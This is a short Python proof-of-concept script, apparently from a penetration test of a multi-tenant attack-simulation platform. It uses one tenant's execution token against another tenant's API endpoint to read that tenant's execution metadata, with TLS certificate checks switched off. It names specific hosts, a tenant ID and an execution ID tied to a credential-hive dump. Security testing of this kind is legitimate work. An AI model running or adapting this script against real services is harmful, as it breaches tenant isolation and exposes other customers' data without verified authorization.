"""C7RCE cross-tenant execution-token test (authorized pentest). Minimal: metadata only, no loot."""
import json, os, ssl, urllib.request, urllib.error
B = "C7RCE6"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)
print(f"==== {B} START ====", flush=True)

def http(url, headers=None, timeout=10):
    req = urllib.request.Request(url, headers=headers or {})
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
    return r.getcode(), r.read().decode("utf-8","replace")

tok = os.environ.get("HACKERFLOW_EXECUTION_TOKEN","")   # balpentest-issued token
hdr = {"X-Execution-Token": tok, "accept":"application/json"}
line("token_tenant", "balpentest (tid 01a27417-fa23-75fc-9b58-63bb5c4bd401)")

# A real JV execution id (SAM/SECURITY/SYSTEM hive dump on host WITH-EDR-NEXT)
JV_EXEC = "01a29d8e-2b65-7846-9d7a-4554f6de3e5c"

# 1. control: JV exec id against balpentest origin (should 404 - not in balpentest DB)
try:
    c, body = http(f"https://balpentest.apps.crimson7.io/attack/api/tasks/executions/{JV_EXEC}", hdr)
    line("control_balp_origin", f"{c} {body[:120]}")
except urllib.error.HTTPError as e: line("control_balp_origin", f"HTTP {e.code}")
except Exception as e: line("control_balp_origin", f"ERR {type(e).__name__}")

# 2. KEY TEST: balpentest token -> JV origin -> JV execution METADATA only (hostname/status), no logs
try:
    c, body = http(f"https://jv.apps.crimson7.io/attack/api/tasks/executions/{JV_EXEC}", hdr)
    try:
        d = json.loads(body); meta = {k: d.get(k) for k in ("id","status","hostname","executionMode")}
        meta["taskTitle"] = (d.get("task") or {}).get("title")
        line("XTENANT_jv_meta", f"{c} {json.dumps(meta)}")
    except Exception:
        line("XTENANT_jv_meta", f"{c} {body[:160]}")
except urllib.error.HTTPError as e: line("XTENANT_jv_meta", f"HTTP {e.code}")
except Exception as e: line("XTENANT_jv_meta", f"ERR {type(e).__name__} {e}")

print(f"==== {B} END ====", flush=True)
